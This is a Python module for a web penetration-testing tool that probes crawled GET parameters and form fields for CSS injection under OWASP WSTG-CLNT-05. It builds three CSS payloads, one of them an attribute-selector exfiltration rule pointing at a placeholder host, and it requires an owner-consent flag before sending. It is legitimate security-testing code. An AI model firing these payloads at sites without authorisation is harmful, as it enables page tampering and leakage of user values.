"""CSS-injection probe for WSTG-CLNT-05 step 2.

WSTG-CLNT-05 asks whether input reflected into a style context (a `style="..."` attribute or
a `<style>` block) lets an attacker inject CSS - for display tampering, or for value
exfiltration via an attribute selector plus a background request. This is the dedicated tool
for step 2:

  - it reuses the input enumeration of the HTML-injection probe (GET parameters from the
    crawl via reflect.candidates, POST form fields from the crawled forms), with the captured
    session;
  - per input it sends three CSS payloads - a style-attribute break-out
    (`red;background:url(//cssmark.test/MARK)`), a style-block rule injection
    (`}#MARKx{background:url(...)}`), and an attribute-selector exfil rule - and reports, by
    looking at WHERE the marker landed in the raw response:
      injected      the CSS payload came back un-encoded INSIDE a style context (style
                    attribute value or <style> block) - CSS injection works;
      escaped       the marker reached a style context but the CSS-significant characters
                    were encoded/stripped (safe);
      not-in-style  the marker is reflected but not in a style context (that is HTML
                    injection, WSTG-CLNT-03, not CSS injection);
      not-reflected the marker did not come back.

Actual value exfiltration (does the background request really reach the attacker) is
out-of-band and needs a collaborator host; that PoC stays manual. The payload contacts only
the --base host; the marker host (cssmark.test) is a non-resolving documentation name and is
never fetched here. Submitting a form can change state, so the send path needs --agree. The
per-WSTG judge (step 3) decides; a style-free reflection is a pass for CLNT-05.

    wstg-cssi --base URL [--katana DIR] [--har DIR] (--list | --all)
              [--agree] [--pause S] [--stop-file F]
"""
from __future__ import annotations

import argparse
import re
import secrets
import sys
import time
from urllib.parse import urlsplit
from pathlib import Path

from . import entrypoints as ep
from . import reflect as reflmod
from . import htmli as htmlimod          # reuse GET/form input enumeration and senders

MAX_INPUTS = htmlimod.MAX_INPUTS
MARKER_HOST = "cssmark.test"
_STYLE_BLOCK = re.compile(r"<style\b[^>]*>(.*?)</style>", re.I | re.S)
_OPEN_STYLE_ATTR = re.compile(r"style\s*=\s*(\"|')", re.I)


def payloads(mark: str) -> list[tuple[str, str, str]]:
    """(context label, CSS sent, the raw substring that proves the CSS survived un-encoded)."""
    url = f"url(//{MARKER_HOST}/{mark})"
    return [
        ("style-attr break", f"red;background:{url}", url),
        ("style-block rule", f"}}#{mark}x{{background:{url}}}", f"}}#{mark}x{{"),
        ("attribute-selector exfil", f'x[a^="{mark}"]{{background:{url}}}', f'[a^="{mark}"]'),
    ]


def style_context(body: str, pos: int) -> str:
    """'style-block' | 'style-attr' | '' for the character at `pos`."""
    for m in _STYLE_BLOCK.finditer(body):
        if m.start(1) <= pos < m.end(1):
            return "style-block"
    window = body[max(0, pos - 1200):pos]
    for m in _OPEN_STYLE_ATTR.finditer(window):
        quote = m.group(1)
        if quote not in window[m.end():]:          # no closing quote before pos
            return "style-attr"
    return ""


def classify(body: str, needle: str, mark: str) -> str:
    """injected | escaped | not-in-style | not-reflected for one response."""
    if not body:
        return "not-reflected"
    idx = body.find(needle)
    if idx != -1 and style_context(body, idx):
        return "injected"
    midx = body.find(mark)
    if midx == -1:
        return "not-reflected"
    return "escaped" if style_context(body, midx) else "not-in-style"


def _worst(results: list[str]) -> str:
    for v in ("injected", "escaped", "not-in-style", "not-reflected"):
        if v in results:
            return v
    return "not-reflected"


def run(args) -> int:
    base = args.base.rstrip("/")
    katana = Path(args.katana) if args.katana else None
    har = Path(args.har) if args.har else None
    sp = urlsplit(base)
    host, netloc, scheme = (sp.hostname or "").lower(), sp.netloc, sp.scheme
    get_cands, states = reflmod.candidates(base, katana, har)
    cookie, _ = reflmod._cookie_for(states, scheme, host) if states else ("", "")
    forms = htmlimod.form_candidates(base, katana, har)

    get_inputs = []
    for path, pairs in get_cands:
        for name, _v in pairs:
            get_inputs.append((path, pairs, name))
    get_inputs = get_inputs[:MAX_INPUTS]

    if args.list:
        print(f"# {len(get_inputs)} GET parameter input(s) and {len(forms)} form(s) from the crawl "
              "(nothing sent). Probe with --all --agree.")
        for path, _pairs, name in get_inputs:
            print(f"GET  {path}?{name}")
        for f in forms:
            inj = ",".join(x.name for x in f.fields if x.name and x.type.lower() in htmlimod._TEXT_TYPES)
            print(f"{f.method:<4} {urlsplit(f.action).path}  fields={inj}")
        if not get_inputs and not forms:
            print("\n(no reflected parameter or form in the crawl; collect katana-crawl / har-browse first)")
        return 0

    if not args.all:
        print("give --all to probe every input (see --list)", file=sys.stderr)
        return 2
    if not args.agree:
        print("injecting CSS into a form submits it and may change state; pass --agree to confirm "
              "the owner agreed", file=sys.stderr)
        return 2
    if not get_inputs and not forms:
        print("no reflected parameter or form found; collect katana-crawl / har-browse first", file=sys.stderr)
        return 4

    mark = "cssmark" + secrets.token_hex(3)
    stop = Path(args.stop_file) if args.stop_file else None
    pl = payloads(mark)
    print(f"# CSS-injection probe on {host}: {len(get_inputs)} GET param(s) + {len(forms)} form(s), "
          f"marker '{mark}'. injected = the CSS came back un-encoded inside a style context.")
    injected_any = False
    answered = 0

    def _probe(label: str, send) -> str:
        nonlocal answered
        results = []
        for plabel, payload, needle in pl:
            if stop and stop.is_file():
                break
            if args.pause and results:
                time.sleep(args.pause)
            a = send(payload)
            if a.status is not None:
                answered += 1
            results.append((plabel, classify(a.body or "", needle, mark)))
        verdict = _worst([r for _, r in results])
        detail = ", ".join(f"{pl_}={r}" for pl_, r in results)
        print(f"  {label}: {verdict}  ({detail})", flush=True)
        return verdict

    print("\n# GET parameters:")
    for path, pairs, name in get_inputs:
        if stop and stop.is_file():
            print("# stopped.", flush=True)
            break
        v = _probe(f"{path}?{name}",
                   lambda payload, _p=(path, pairs, name): ep.fetch(
                       htmlimod._get_url(_p, scheme, netloc, payload), cookie=cookie))
        injected_any = injected_any or v == "injected"

    if forms:
        print("\n# form fields (submitting forms - mutating):")
        for form in forms:
            if stop and stop.is_file():
                break
            for field in [f for f in form.fields if f.name and f.type.lower() in htmlimod._TEXT_TYPES]:
                if stop and stop.is_file():
                    break
                v = _probe(f"{form.method} {urlsplit(form.action).path} [{field.name}]",
                           lambda payload, _f=form, _n=field.name: htmlimod._submit_field(_f, _n, payload, cookie))
                injected_any = injected_any or v == "injected"

    if answered == 0:
        print("\nno request got an answer; check the scope and the capture.", file=sys.stderr)
        return 4

    if injected_any:
        print("\n# SUSPECTED-css-injection: an input reflected CSS un-encoded into a style context. "
              "Confirm display tampering, and build the attribute-selector exfil PoC by hand with a "
              "collaborator host (the background request is out-of-band).")
    else:
        print("\n# no input reflected CSS un-encoded into a style context (escaped / not-in-style / "
              "not-reflected). A not-in-style reflection is HTML injection - see WSTG-CLNT-03.")
    print("\n# Record each input, context, and injected/escaped in css-injection-tests. The judge "
          "(step 3) decides; input that never reaches a style context is a pass for CLNT-05.")
    return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="wstg-cssi", description=__doc__.split("\n\n")[0])
    ap.add_argument("--base", required=True, help="base URL (the only host contacted)")
    ap.add_argument("--katana", help="katana-crawl evidence folder (parameters and forms)")
    ap.add_argument("--har", help="har-browse evidence folder (more parameters, the session)")
    ap.add_argument("--list", action="store_true", help="list candidate inputs, send nothing")
    ap.add_argument("--all", action="store_true", help="probe every input")
    ap.add_argument("--pause", type=float, default=0, help="seconds between requests")
    ap.add_argument("--stop-file", help="stop gracefully as soon as this file exists")
    ap.add_argument("--agree", action="store_true",
                    help="confirm the owner agreed (injecting into a form submits it)")
    return run(ap.parse_args(argv))


if __name__ == "__main__":
    raise SystemExit(main())
